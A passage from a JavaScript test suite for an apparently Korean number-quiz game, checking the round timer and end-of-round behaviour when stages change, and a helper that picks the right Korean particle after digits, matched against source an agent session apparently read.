    for (const game of [loop, harness]) expect(game).toMatch(/state\.stageId = b\.dataset\.stage;\s+savePrefs\(\);\s+syncToggles\(\);\s+startRound\(\);/)
  })

  it('end as they should, until another stage is chosen after the end', () => {
    const played = [1, 2, 3, 4, 5].reduce((round) => answerRightly(round), begin())
    expect([played.score, left(played)]).toEqual([40, 90])
    const over = pass(pass(played, 89), 1)
    expect([over.phase, left(over), answerRightly(over).score]).toEqual(['over', 0, 40])
    // As we played it in Chrome: no time is left, and the points go on.
    const endless = pass(otherStage(over, false), 95)
    expect([endless.phase, left(endless), pass(answerRightly(endless), 1000).phase]).toEqual(['answer', 0, 'answer'])
    const again = otherStage(over, true)
    expect([again.score, left(again), pass(again, 90).phase]).toEqual([0, 90, 'over'])
    // Before the end, the clock goes on.
    expect(pass(otherStage(played, false), 90).phase).toBe('over')
  })

  it('have a particle that is right after some digits only, where the project has a helper for it', () => {
    const right = GAMES.map((game) => Array.from({ length: 10 }, (_, d) => d).filter((d) => fits(d + 10, game)))
    expect(right).toEqual([[2, 4, 5, 9], [0, 1, 3, 6, 7, 8], []])
    expect([josa(0, '을', '를'), josa(12, '을', '를'), josa(20, '이에요', '예요')]).toEqual(['0을', '12를', '20이에요'])
    // The helper, as Muse read it in js/speed.js.
    const read = session.lanes[1]!.items.flatMap((item) => (item.kind === 'tool' ? [item.result ?? ''] : [])).join('\n')
    const [, digits] = /var DIGIT_JONG = \{([^}]*)\}/.exec(read)!
    expect([...digits!.matchAll(/(\d):/g)].map((m) => Number(m[1]))).toEqual(right[1])
    expect(read).toContain("function josa(word, withB, noB) { return word + (jong(word) ? withB : noB); }")
  })
})
